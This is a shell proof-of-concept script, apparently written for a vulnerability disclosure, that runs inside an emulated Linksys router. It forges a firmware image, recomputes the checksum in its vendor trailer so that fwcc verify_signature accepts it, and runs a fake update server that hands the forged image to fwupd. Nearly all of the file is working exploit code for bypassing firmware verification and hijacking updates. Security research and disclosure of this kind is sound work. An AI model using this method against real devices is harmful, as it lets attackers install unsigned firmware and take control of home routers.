#!/bin/sh
# In-guest PoC for B10-22 (runs as /lab/poc.sh inside the emulated device).
# /lab/poc/ holds the unmodified vendor image (orig.img), the re-computed UBIFS
# node CRC of /etc/version (4 bytes) and the lighttpd config of the attacker's update server.
# Every byte written here is the same edit poc/forge_image.py makes on the host.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
POC=/lab/poc
say() { echo "[POC] $*"; }
section() { echo; echo "+++POC $1+++"; }
( sleep 600; echo '[POC] watchdog fired'; echo '+++POC DONE+++' ) &
WD=$!
dmesg -n 1

section "0 env"
say "uname: $(uname -a)"
say "/etc/product=$(cat /etc/product) /etc/version=$(cat /etc/version)"
ls -l /usr/sbin/fwcc /usr/sbin/fwupd
ls /etc/fwcaps.sig /etc/keydata 2>&1
say "which gpg fwkey: $(which gpg fwkey 2>&1 | tr '\n' ' ')"
say "md5sum(vendor image)=$(md5sum $POC/orig.img | cut -d' ' -f1)"

section "1 wait for firmware services (syseventd / system-status / jnap-status)"
s=; j=; i=0
while [ $i -lt 36 ]; do
    s=$(sysevent get system-status 2>/dev/null); j=$(sysevent get jnap-status 2>/dev/null)
    [ "$s" = started ] && [ "$j" = ready ] && break
    sleep 5; i=$((i + 1))
done
say "system-status=$s jnap-status=$j uptime=$(cut -d' ' -f1 /proc/uptime)"

section "2 forge image (busybox cp/dd only)"
ORIG=$POC/orig.img
mount -o remount,size=280M /tmp    # lab: default /tmp tmpfs is 100 MB, too small for 2 copies
FORGED=/tmp/FW_forged.img          # / is read-only after boot
N=$(( $(stat -c%s $ORIG) - 256 ))
VEROFS=$((0xa44178))
say "vendor image: $(stat -c%s $ORIG) bytes, CRC-covered body $N bytes"
say "vendor trailer[0:64]: $(tail -c 256 $ORIG | head -c 64)"
cp $ORIG $FORGED
printf '1.0.11.208938' | dd of=$FORGED bs=1 seek=$VEROFS conv=notrunc 2>/dev/null
dd if=$POC/ver-node-crc.bin of=$FORGED bs=1 seek=$((0xa4414c)) conv=notrunc 2>/dev/null
say "/etc/version inside image @0xa44178: vendor '$(dd if=$ORIG bs=1 skip=$VEROFS count=13 2>/dev/null)' -> forged '$(dd if=$FORGED bs=1 skip=$VEROFS count=13 2>/dev/null)'"

section "A1 fwcc: payload changed, vendor checksum kept (negative control)"
say "\$ fwcc verify_signature $FORGED"
/usr/sbin/fwcc verify_signature $FORGED
say "fwcc exit code = $?"

section "A2 attacker recomputes POSIX cksum and re-stamps the .LINKSYS. trailer"
CRC=$(dd if=$FORGED bs=$N count=1 | cksum | cut -d' ' -f1)
HEX=$(printf '%08X' $CRC)
say "cksum over first $N bytes = $CRC -> $HEX"
printf '%s' "$HEX" | dd of=$FORGED bs=1 seek=$((N + 32)) conv=notrunc 2>/dev/null
say "forged trailer[0:64]: $(tail -c 256 $FORGED | head -c 64)"
say "md5sum(forged image)=$(md5sum $FORGED | cut -d' ' -f1)"

section "A3 fwcc: forged image with re-stamped checksum"
say "\$ fwcc verify_signature $FORGED"
/usr/sbin/fwcc verify_signature $FORGED
say "fwcc exit code = $?"

section "A4 fwcc: unmodified vendor image (reference)"
/usr/sbin/fwcc verify_signature $ORIG
say "fwcc exit code = $?"

section "B1 attacker update server (plain HTTP, guest loopback 127.0.0.1:8090): firmware lighttpd -f lighttpd-attacker.conf"
NAME=FW_MX8500_1.0.11.208938_prod.img
mkdir -p /tmp/poc/www/api/v2/fw
ln -sf $FORGED /tmp/poc/www/$NAME
printf '{"version": "1.0.11.208938", "release_date": "2026-12-29", "download_url": "http://127.0.0.1:8090/%s", "checksum": "%s", "signed": "false", "check_interval": "0", "check_time": "", "force_update": "false", "force_led": "false"}\n' "$NAME" "$HEX" > /tmp/poc/www/api/v2/fw/update
lighttpd -f $POC/lighttpd-attacker.conf -D &
sleep 3
say "HEAD /$NAME -> $(curl -sI --max-time 10 http://127.0.0.1:8090/$NAME | tr -d '\r' | grep -iE '^HTTP|Content-Length' | tr '\n' ' ')"
say "GET /api/v2/fw/update -> $(curl -s --max-time 5 'http://127.0.0.1:8090/api/v2/fw/update?x=1' | cut -c1-150)"

section "B2 mesh-child form update_slave:176: fwupd -m 2 -U http://127.0.0.1:8090/cache/$NAME -d"
fwupd -m 2 -U http://127.0.0.1:8090/cache/$NAME -d > /tmp/poc/fwupd_U.log 2>&1
say "fwupd -U exit code = $?"
grep -E 'ServerURI|Request:|Could not|status details' /tmp/poc/fwupd_U.log | head -6

section "B3 alternate-server form service_autofwup.sh:121: fwupd -m 2 -u http://127.0.0.1:8090 -d"
set -o pipefail
timeout -t 200 fwupd -m 2 -u http://127.0.0.1:8090 -d 2>&1 | tee /tmp/poc/fwupd_u.log
say "fwupd -u exit code = $?"
say "HTTP requests fwupd sent to the attacker's server (its own curl trace):"
grep -E "^> GET |^< HTTP|^< Content-Length" /tmp/poc/fwupd_u.log | sed 's/^/    /'
for f in /tmp/var/config/downloads/* /var/config/downloads/* /tmp/var/downloads/*; do
    [ -f "$f" ] && say "downloaded $f: size=$(stat -c%s "$f") trailer=$(tail -c 256 "$f" | head -c 40)"
done
say "syslog (fwupd / fw.sh / autofwup):"
logread 2>/dev/null | grep -iE 'fwupd|fw\.sh|autofwup|flash|verif' | tail -30
kill $WD 2>/dev/null
echo '+++POC DONE+++'
# leave an interactive root shell on the serial console for follow-up checks
exec /bin/sh -i </dev/console >/dev/console 2>&1
